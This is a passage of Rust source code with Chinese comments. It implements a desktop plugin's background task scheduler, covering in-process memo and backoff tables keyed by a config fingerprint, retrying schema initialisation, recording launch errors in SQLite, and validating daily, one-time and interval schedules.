fn effective_last_run(db: Option<&str>, memo: Option<&str>) -> Option<String> {
    match (db, memo) {
        (Some(a), Some(b)) => Some(if a >= b { a.to_string() } else { b.to_string() }),
        (Some(a), None) => Some(a.to_string()),
        (None, Some(b)) => Some(b.to_string()),
        (None, None) => None,
    }
}

/// 进程内那份"这条已经在本次运行里起过了"的兜底记录。
///
/// 带着配置指纹是必需的，不是顺手：`fired_memo` 拦的是"**这一份配置**在库里还写着
/// 没跑过（那次 UPDATE 失败）时别再起第二遍"。用户在插件页改了调度时刻之后，
/// 库里那条的 `last_run` 已经按新时刻重置，这条兜底就不再属于当前配置。
#[derive(Debug, Clone)]
struct Memo {
    /// 启动成功的时刻（`%Y-%m-%d %H:%M:%S`，与库里那格同格式）
    at: String,
    /// 记下它时的 [`task_stamp`]
    stamp: String,
}

/// 取这条任务的进程内兜底时刻；配置指纹与记录时不一致就**当场作废并从表里删掉**。
///
/// 原先读的是 `fired_memo.get(&task.id).cloned()`：改过时刻的任务在这一轮之后
/// 仍然带着上一个时刻的戳，于是新时刻到点也不起程序 —— 而面板那一格显示
/// "上次执行＝空"、日志一个字没有（插件页那句"改了时刻会连同「上次执行」一起重置"
/// 只对了一半：库里重置了，本进程没有）。同文件的退避表早就按 `task_stamp`
/// 作废自己（见 [`in_backoff`]：配置一换就重新武装），这里补的是同一条规则缺的另一半。
/// 作废之后本进程的行为与重启一次完全一致 —— 这张表本来就不跨进程。
fn take_memo(
    memo: &mut std::collections::HashMap<i64, Memo>,
    id: i64,
    stamp: &str,
) -> Option<String> {
    match memo.get(&id) {
        Some(m) if m.stamp == stamp => Some(m.at.clone()),
        Some(_) => {
            memo.remove(&id);
            None
        }
        None => None,
    }
}

/// 后台检查循环。
///
/// 30 秒的间隔按 500ms 小片睡：`stop()` 置位后最多 500ms 就能退出，
/// 不必等满一整轮间隔（停用插件时若等它睡满，会把调用方挂住半分钟）。
/// 保证 `scheduled_tasks` 表存在，且**只在成功时落闩**。
///
/// `Scheduler::start()` 那一次失败不该钉死整个进程：数据目录可能在开机之后才出现
/// （USB / 网络盘 —— 会等它的人正是把数据放那种盘上的人）、杀软可能正占着 `-wal`、
/// 第二个实例正在退出。番茄钟与记账两条兄弟路径都是这个形状（`ensure_pomodoro_db`、
/// `ensure_accounting_db`），本文件此前只有"启动时试一次"。
///
/// 闩刻意做成调用方传进来的 `AtomicBool`（而不是进程级 static）：调度线程与
/// `start()` 各持一份克隆，测试能在自己的隔离目录里重跑这套判定。
fn ensure_schema_ready(ready: &AtomicBool) -> bool {
    if ready.load(Ordering::Relaxed) {
        return true;
    }
    match init_db() {
        Ok(()) => {
            ready.store(true, Ordering::Relaxed);
            true
        }
        Err(e) => {
            tracing::error!("定时任务表初始化失败，下次调用会重试: {e}");
            false
        }
    }
}

fn check_loop(stop: Arc<AtomicBool>, schema_ready: Arc<AtomicBool>) {
    // 两张只在本进程有效的兜底表（重启即清零，库里那份才是准）：
    // last_run 写库失败时记下的启动时刻、以及连续启动失败的次数。
    let mut fired_memo: std::collections::HashMap<i64, Memo> = std::collections::HashMap::new();
    let mut backoffs: std::collections::HashMap<i64, Backoff> = std::collections::HashMap::new();
    // 配置解不开的任务：每个调度窗口只说一次（30 秒一条会把日志本身刷成噪声，
    // 与本文件对退避日志的口径一致）
    let mut bad_config_window: std::collections::HashMap<i64, String> =
        std::collections::HashMap::new();
    while !stop.load(Ordering::SeqCst) {
        for _ in 0..(CHECK_INTERVAL_MS / 500) {
            if stop.load(Ordering::SeqCst) {
                return;
            }
            std::thread::sleep(Duration::from_millis(500));
        }
        // `start()` 那一次建表失败不该钉死一辈子（见 `ensure_schema_ready`）
        ensure_schema_ready(&schema_ready);
        let now = Local::now();
        let tasks = get_all_tasks();
        for task in &tasks {
            let window = backoff_window(task, &now);
            let stamp = task_stamp(task);
            if in_backoff(backoffs.get(&task.id), &window, &stamp) {
                continue;
            }
            // 条数就几条，克隆一份把兜底时刻套上去，比到处传参数好读
            let memo = take_memo(&mut fired_memo, task.id, &stamp);
            let mut t = task.clone();
            t.last_run = effective_last_run(task.last_run.as_deref(), memo.as_deref());
            match run_check(&t, &now) {
                RunDecision::Run => {
                    record_launch(&t, &mut fired_memo, &mut backoffs, &window, &stamp);
                }
                RunDecision::BadConfig(why) => {
                    if bad_config_window
                        .get(&task.id)
                        .map(|seen| *seen != window)
                        .unwrap_or(true)
                    {
                        tracing::warn!(
                            "定时任务 #{} 的调度配置解不开，它永远不会执行（{why}）；\
                             在插件页改正这一条的时刻即可恢复",
                            task.id
                        );
                        record_last_error(
                            task.id,
                            Some(&format!("调度配置解不开，永远不会执行：{why}")),
                        );
                        bad_config_window.insert(task.id, window.clone());
                    }
                }
                RunDecision::Wait => {}
            }
        }
    }
}

/// 把这一次没能启动/不会执行的原因写进任务行（`None` = 这次成功，清掉旧账）。
///
/// 库里存一份而不是只留内存：插件页刷新时读的就是这一行，进程重启后也还看得见
/// 上次为什么没起来。写失败只记日志 —— 不能因为"记不下原因"把调度本身搞红。
fn record_last_error(id: i64, why: Option<&str>) {
    let Ok(conn) = open() else { return };
    if let Err(e) = conn.execute(
        "UPDATE scheduled_tasks SET last_error=?1 WHERE id=?2",
        rusqlite::params![why, id],
    ) {
        tracing::warn!("记录定时任务 #{id} 的失败原因失败: {e}");
    }
}

/// 启动一次并把结果记进两张兜底表。
fn record_launch(
    t: &ScheduledTask,
    fired_memo: &mut std::collections::HashMap<i64, Memo>,
    backoffs: &mut std::collections::HashMap<i64, Backoff>,
    window: &str,
    stamp: &str,
) {
    // 快照之后、真正 spawn 之前再复核一次：删掉/停用/改过配置的任务不许按旧快照启动。
    if !still_launchable(t) {
        tracing::info!(
            "定时任务 #{} 在本轮快照之后被删除、停用或改动，本次不启动",
            t.id
        );
        return;
    }
    let outcome = execute_task(t);
    // 面板上"启用 / 上次执行：从未"分不出"还没到点"与"每次都被拒"。把原因写回任务行，
    // 成功启动时清掉；写失败只留日志，不能因为记不下原因把调度本身搞红。
    match &outcome {
        LaunchOutcome::Fired(_) => record_last_error(t.id, None),
        LaunchOutcome::Refused(why) | LaunchOutcome::Transient(why) => {
            record_last_error(t.id, Some(why))
        }
    }
    let fired_at = apply_attempt(backoffs, t.id, window, stamp, &outcome);
    if let Some(at) = fired_at {
        // 连配置指纹一起记：改了这条任务的时刻之后，这个戳就不再代表当前配置
        // （见 [`take_memo`]）
        fired_memo.insert(
            t.id,
            Memo {
                at,
                stamp: stamp.to_string(),
            },
        );
    }
}

/// 把一次尝试的结果记进退避表，返回"真的启动了"的时刻（没有启动则 `None`）。
///
/// 纯函数（不起进程、不碰库），三个臂都能单测。
fn apply_attempt(
    backoffs: &mut std::collections::HashMap<i64, Backoff>,
    id: i64,
    window: &str,
    stamp: &str,
    outcome: &LaunchOutcome,
) -> Option<String> {
    match outcome {
        LaunchOutcome::Fired(at) => {
            backoffs.remove(&id);
            return Some(at.clone());
        }
        LaunchOutcome::Refused(why) => {
            // 永久拒绝：跨窗口也不再试。计数直接给到阈值，省掉"还剩几次"这套歧义。
            tracing::warn!(
                "定时任务 #{id} 不再重试（{why}）；在插件页改正这条任务的目标后会重新试一次"
            );
            backoffs.insert(
                id,
                Backoff {
                    count: LAUNCH_FAILURE_BACKOFF_AFTER,
                    window: window.to_string(),
                    stamp: stamp.to_string(),
                    given_up: true,
                },
            );
        }
        LaunchOutcome::Transient(why) => {
            let b = backoffs.entry(id).or_insert(Backoff {
                count: 0,
                window: window.to_string(),
                stamp: stamp.to_string(),
                given_up: false,
            });
            // 窗口或配置换过 ⇒ 这份计数属于上一个时段，重新武装
            if b.window != window || b.stamp != stamp {
                b.count = 0;
                b.window = window.to_string();
                b.stamp = stamp.to_string();
                b.given_up = false;
            }
            b.count += 1;
            tracing::debug!("定时任务 #{id} 本时段第 {} 次启动没成功: {why}", b.count);
            if b.count == LAUNCH_FAILURE_BACKOFF_AFTER {
                tracing::warn!(
                    "定时任务 #{id} 连续 {} 次没能启动，本时段内不再重试，下一个时段再试一次；\
                     目标已卸载或不在白名单里的话，请直接删掉或改正这条任务",
                    b.count
                );
            }
        }
    }
    None
}

/// 后台调度线程句柄。
pub struct Scheduler {
    stop: Arc<AtomicBool>,
    handle: Mutex<Option<std::thread::JoinHandle<()>>>,
}

impl Scheduler {
    pub fn start() -> Arc<Self> {
        // 建表失败不再只是"记一笔然后放弃"：同一份闩交给调度线程，它每轮还会再试
        let schema_ready = Arc::new(AtomicBool::new(false));
        ensure_schema_ready(&schema_ready);
        let s = Arc::new(Self {
            stop: Arc::new(AtomicBool::new(false)),
            handle: Mutex::new(None),
        });
        let stop = Arc::clone(&s.stop);
        let handle = std::thread::Builder::new()
            .name("scheduler".into())
            .spawn(move || check_loop(stop, Arc::clone(&schema_ready)))
            .map_err(|e| tracing::error!("启动调度线程失败: {e}"))
            .ok();
        // spawn 失败时 .ok() 已经是 None：调度线程没起来，句柄留 None
        *s.handle.lock().unwrap_or_else(|e| e.into_inner()) = handle;
        // spawn 失败时上面已 error，别再谎报「已启动」
        if s.handle.lock().unwrap_or_else(|e| e.into_inner()).is_some() {
            tracing::info!("定时任务调度线程已启动");
        }
        s
    }

    /// 请求停止：置位后由调度线程自行在下一个 500ms 分片退出。
    ///
    /// 刻意不 `join()`：调用方是主线程（插件 cleanup），而线程此刻可能正在
    /// 拉起目标程序，等它会卡住界面。取走句柄即 detach。
    pub fn stop(&self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = self.handle.lock().unwrap_or_else(|e| e.into_inner()).take();
        tracing::info!("定时任务调度线程已请求停止");
    }
}

/// 调度描述（用于显示）。
pub fn describe_schedule(schedule_type: &str, schedule_time: &str) -> String {
    match schedule_type {
        "daily" => format!("每日 {schedule_time}"),
        "once" => format!("一次性 {schedule_time}"),
        "interval" => match parse_interval_checked(schedule_time) {
            Ok((s, e, n)) => {
                format!(
                    "每 {n} 分钟 ({:02}:{:02} ~ {:02}:{:02})",
                    s / 60,
                    s % 60,
                    e / 60,
                    e % 60
                )
            }
            Err(err) => format!(
                "间隔执行（{schedule_time} 读不出：{}）",
                interval_err_hint(err)
            ),
        },
        _ => format!("{schedule_type} {schedule_time}"),
    }
}

/// 校验调度配置。返回 (ok, error_msg)。
pub fn validate_schedule(schedule_type: &str, schedule_time: &str) -> (bool, String) {
    let t = schedule_time.trim();
    if t.is_empty() {
        return (false, "执行时间不能为空".into());
    }
    match schedule_type {
        "daily" => match parse_hhmm_checked(t) {
            Ok(_) => (true, String::new()),
            Err(e) => (false, clock_err_hint("每日定时", e)),
        },
        "once" => {
            if NaiveDateTime::parse_from_str(t, "%Y-%m-%d %H:%M").is_ok() {
                (true, String::new())
            } else {
                (false, "一次性格式应为 YYYY-MM-DD HH:MM".into())
            }
        }
        "interval" => match parse_interval_checked(t) {
            Ok(_) => (true, String::new()),
            Err(e) => (false, interval_err_hint(e)),
        },
        _ => (false, format!("未知调度类型: {schedule_type}")),
    }
}

#[cfg(test)]
mod tests;
